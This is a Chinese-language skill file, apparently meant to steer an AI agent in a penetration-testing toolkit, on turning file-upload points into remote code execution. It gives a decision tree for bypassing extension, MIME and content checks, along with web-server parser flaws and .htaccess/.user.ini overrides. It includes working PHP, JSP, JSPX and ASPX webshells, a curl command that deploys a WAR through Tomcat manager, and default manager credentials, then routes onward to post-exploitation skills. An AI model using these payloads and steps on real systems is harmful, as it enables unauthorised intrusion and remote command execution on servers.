---
name: file-upload-to-rce
description: |
  文件上传到 RCE 方法与绕过决策树。覆盖后缀绕过（大小写/双写/phtml/pht/phar/`.htaccess`/`.user.ini`）、
  MIME 伪造、内容魔术字节（GIF89a）、各 webserver 解析漏洞（Apache 多解析/Nginx cgi.fix_pathinfo/IIS 短文件/解析）、
  落地形态（直接 webshell/图片马+包含/WAR 部署 Tomcat/JSP JSPX/ASPX）、与 upload-webshell 工具与 php-payload-builder 衔接。
  触发场景：目标有文件上传点、上传 .php/.jsp/.aspx 被拦、改后缀绕过、上传图片马、.htaccess/.user.ini 覆盖解析、
  Tomcat manager 部署 WAR、Nginx 解析漏洞、想从上传拿 webshell、上传成功但访问不执行、CTF 上传题时使用。
---

# SKILL: File Upload to RCE — 绕过与落地

你处理的是"目标有上传点但拦 webshell 后缀，如何绕过让上传的文件被执行"。

**核心原则**：后缀 → MIME → 内容 → 解析 四层依次绕过。生成 PHP payload 用 `php-payload-builder`（别在 bash 里手搓 `$` 转义）。直接上传用 `upload-webshell` 工具。

---

## 0. QUICK START 绕过优先序

```text
1. 直传 .php/.jsp/.aspx          → 被拦就降级
2. 同族后缀 .phtml/.pht/.phar     → PHP 同族常能执行
3. 双写/截断 .php5/.php7/.PHP     → 大小写/版本号
4. .htaccess / .user.ini 覆盖     → 让 .jpg 当 PHP 解析
5. 图片马 + 解析漏洞/包含          → 上传 GIF89a+shell.jpg,靠解析漏洞或LFI触发
6. WAR 部署 (Java)               → manager 后台
```

---

## 1. 绕过决策树

```
后缀黑名单？
├─ .php 被拦
│   ├─ .phtml / .pht / .phar / .php3 / .php4 / .php5 / .php7
│   ├─ 大小写 .PHP / .PhP
│   ├─ 双写 .pphp（过一次 strip）/.php.php
│   ├─ 截断 x.php%00.jpg / x.php\x00.jpg（旧 PHP/Java）
│   └─ 无：转 .htaccess/.user.ini
│
├─ MIME 白名单 (image/jpeg)？
│   ├─ 改 Content-Type: image/jpeg + 后缀 .php
│   ├─ Content-Type 嗅神核容器不校验文件头
│   └─ 校验文件头 → 加 GIF89a 魔术字节前缀
│
├─ 内容校验（getimagesize）？
│   ├─ 图片马：真实小图片尾插 PHP 代码
│   ├─ GIF89a 魔术字节 + payload
│   └─ exif 伪装
│
└─ 路径可控 / 文件名可控
   ├─ 上传到 webroot → 直接访问执行
   ├─ 上传到非 webroot → 需 LFI/包含触发（file-inclusion）
   └─ 文件名注入 ../ 实现路径穿越覆盖
```

## 2. 各 webserver 解析漏洞

| Server | 漏洞 | 利用 |
|---|---|---|
| **Apache** | 多后缀解析：`x.php.jpg` 按第一个 `.php` 处理（mod_php 配置下） | 上传 `shell.php.jpg` |
| **Apache** | `.htaccess` 覆盖：`AddType application/x-httpd-php .jpg` | 先传 .htaccess 再传 .jpg |
| **Nginx** | `cgi.fix_pathinfo=1`：`x.jpg/.php` 走 PHP-CGI | 上传 `shell.jpg`，访问 `shell.jpg/.php` |
| **Nginx** | path-info：`x.jpg/a.php` | 同上 |
| **IIS** | 短文件名 8.3 暴露 | `dir /x` 列短名 |
| **IIS 6.0** | `.asp;.jpg` 截断 | 上传 `shell.asp;.jpg` |
| **IIS 7.0+** | fastcgi `cgi.fix_pathinfo` | 同 Nginx |
| **Tomcat** | WAR 部署（manager） | 上传 .war 直接部署 |

## 3. `.htaccess` / `.user.ini` 覆盖

### .htaccess（Apache）
```text
# 先上传 .htaccess（Apache 读 webroot 的 .htaccess）
AddType application/x-httpd-php .jpg
# 之后上传的 shell.jpg 当 PHP 执行
```

### .user.ini（PHP-FPM，Nginx+PHP）
```text
# 上传 .user.ini 到 webroot（PHP 每个目录自动加载 .user.ini）
auto_prepend_file=shell.jpg
# 之后该目录所有 .php 请求会先 prepend shell.jpg
```

## 4. 图片马

```bash
# 真实小图 + shell 拼接
cat legit.gif shell.php > shell.gif
# 访问需靠 LFI/解析漏洞触发
# GIF89a 头伪装
printf 'GIF89a<?php system($_GET["c"]);?>' > shell.gif
```

触发需配合 LFI（`file-inclusion` 类漏洞）或上述解析漏洞。

## 5. Java 栈落地

### Tomcat WAR 部署
```bash
# 1. 生成 WAR（含 webshell.jsp）
jar -cvf shell.war webshell.jsp
# 2. manager 后台部署
curl -u tomcat:tomcat -F "deploy=@shell.war" http://t/manager/text/deploy?path=/x
# 3. 访问 http://t/x/webshell.jsp
```
manager 凭据弱口令：`tomcat/tomcat`/`admin/admin`/`tomcat/s3cret`。

### JSP/JSPX 直传
```text
<%-- shell.jsp --%>
<%
String c = request.getParameter("c");
java.io.BufferedReader br = new java.io.BufferedReader(new java.io.InputStreamReader(Runtime.getRuntime().exec(c).getInputStream()));
String l; while((l=br.readLine())!=null) out.println(l);
%>

<!-- JSPX 绕过 .jsp 拦（XML 形式） -->
<jsp:root xmlns:jsp="http://java.sun.com/JSP/Page" version="2.0">
  <jsp:scriptlet>
    Runtime.getRuntime().exec(request.getParameter("c"));
  </jsp:scriptlet>
</jsp:root>
```

## 6. .NET 栈

```text
<!-- shell.aspx -->
<%@ Page Language="C#" %>
<% System.Diagnostics.Process.Start("cmd.exe","/c " + Request["c"]); %>

<!-- .ashx 更隐蔽（IIS handler） -->
```

---

## 7. 升级路径

```
上传成功？
├─ 直接执行（webroot + 后缀生效）
│   → webshell → remote-cmd-execution → nps-operator 收口
├─ 上传但访问不执行
│   ├─ 解析漏洞触发（见 §2）
│   ├─ LFI 包含触发（图片马）
│   └─ .htaccess/.user.ini 覆盖解析
└─ 上传无 webroot
   ├─ 文件名注入穿越到 webroot
   └─ 配合其他包含漏洞
```

---

## 必须避免的坑

1. **bash 手搓 PHP payload 必坏** — `$_GET` 的 `$` 在双引号 here-doc 里被 bash 展开。用 `php-payload-builder` skill 或单引号。
2. **upload-webshell 工具是直通** — 已封好请求信封，别重复手写 multipart。
3. **截断 `%00` 多在现代 PHP 失效** — PHP 5.3+ 修复；Java URLConnection 仍有部分可。
4. **`.htaccess` 只 Apache 生效** — Nginx 不读 .htaccess，该改 `.user.ini`（PHP-FPM）。
5. **文件名校验常被忽略路径穿越** — 文件名含 `../` 可写到 webroot 外，或覆盖已有 .php。
6. **WAR 部署需 manager 凭据** — 多数生产环境已删 `/manager`，别死磕。
7. **上传后访问 404 要看落点** — 很多应用上传到非 webroot 的 uploads/，需配合路径或解析漏洞。

## Reference 文件使用指南

| 场景 | 读取文件 | 触发条件 |
|---|---|---|
| 后缀/MIME/内容三维绕过矩阵 + 各 webserver 解析漏洞详解 | `references/bypass-techniques.md` | 基础后缀被拦，需要找某 server 的具体绕过 |
| Tomcat/JBoss WAR 部署 + manager 暴力破解 + 内存马 | `references/war-deploy.md` | Java 栈上传；manager 后台可用 |
| 本地 PAT 语料 Upload Insecure Files | `../payloads-all-the-things/references/Upload Insecure Files/README.md` | 需要更多上传绕过变体 |

## 与其他 skill 的关系

- PHP payload 生成（避免 bash 转义） → `php-payload-builder`
- `upload_webshell` 工具直接调用 → tools/upload-webshell.ts
- 解析漏洞/包含触发图片马 → SSRF/LFI 类，参考 `pentest-playbook`
- 拿 shell 后命令执行 → `remote-cmd-execution`
- NPS 收口（控制面从 webshell 转 NPS）→ `nps-operator`、`redis-webroot-rce`（Redis 写 webroot 是本 skill 的内网变种）
- Java 栈整体 → `known-product-exploit`
- 全方法学路由 → `pentest-playbook`
